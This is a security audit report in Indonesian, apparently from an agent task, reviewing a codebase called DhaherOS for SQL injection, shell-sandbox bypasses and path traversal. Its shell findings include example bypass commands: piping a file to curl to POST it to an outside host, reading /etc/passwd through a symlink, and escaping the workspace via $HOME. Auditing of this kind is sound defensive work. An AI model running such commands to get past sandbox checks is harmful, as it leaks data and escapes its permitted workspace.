# R28 Injection Audit — task 60w6-b (DhaherOS). Tanpa ubah kode; hanya laporan.
## 1) SQL (src/db.ts, src/entities.ts) — PASS
- Semua nilai eksternal lewat prepared `?`: db.ts:133-136 (insertTask), :153-160 (insertEvent), :237/:244/:382 (UPDATE id=?); entities.ts:114-117, :212-215, :297-300; knowledge.ts:126-134, :238-245.
- Template literal SQL hanya interpolasi predikat STATIS dgn param terikat: db.ts:188 `${where…}` dari butir hardcoded "task_id = ?" (:173-186); db.ts:212/:215 `${w}` sama (:200-210); scheduler.ts:106-109 SQL tetap+params. Tidak ada concat input user ke SQL; DDL statis (db.ts:11-43, entities.ts:19-46).
## 2) Shell — executor + commandPathViolations (paths.ts:44-73)
- Eksekusi nyata = `/bin/sh <script>` (executor.ts:129-134; worker.ts:569-576) → metachar `$()` `` ` `` `|` `;` `&` hidup. commandPathViolations HANYA deny-path, BUKAN allowlist biner/metachar (tidak ada allowlist di repo).
- F-1 (medium): env-expansion lolos static normalize — `echo x > $HOME/../e.txt`: paths.ts:67-68 join(ws,"$HOME/../e")→ws/x dianggap inside; runtime $HOME=workspace (executor.ts:77) → tulis KELUAR workspace.
- F-2 (medium): `|`/`$()` tak pernah ditolak — `cat s.txt | curl -X POST d.io --data-binary @-` lolos (tidak ada path luar literal) → egress network; paths.ts:44-73 tak ada deteksi `$(`/pipe.
- F-3 (low): symlink dalam workspace (`ln -s /etc l; cat l/passwd`) tak terdeteksi — tak ada realpath check (paths.ts:44-73).
- Mitigasi eksisting: abs path luar tertangkap absRe (paths.ts:52-56), `..` per-token (:59-70), `~` (:62-65); child env bersih AT-09 (executor.ts:75-78).
## 3) Path traversal — knowledge ingest + workspace mkdir
- Ingest PASS: path.resolve + isInside KNOWLEDGE_ROOT (knowledge.ts:91-101), denial ter-audit (:94-100). Residual: symlink di bawah knowledge root → readFileSync (:106) mengikuti link = baca luar root.
- Workspace: createTask TIDAK mkdir dari input — wajib existsSync+isDirectory (index.ts:299-301) setelah isInside WS_ROOT (:290-298); scheduler sama (scheduler.ts:72-76).
- mkdir internal aman: db.ts:6 (DATA_DIR, env operator), knowledge.ts:15, executor.ts:103 + worker.ts:564-565 = ARTIFACTS_ROOT/<task.id> (id UUID server-side, index.ts:358).
- Catatan minor: artifactsDir(id) (executor.ts:65-67) di taskDetail ter-gate getTask() dulu (index.ts:443-444) → traversal %2F butuh row id jahat (tak bisa via API); decodeURIComponent malformed (index.ts:598) bisa throw → 500.
## Kesimpulan
SQL bersih. Shell = heuristic deny-path, bukan allowlist (F-1..F-3, perbaikan OPEN — batasan tugas: tanpa edit kode). Traversal kontrol utuh + 2 residual (symlink ingest, decode 500).
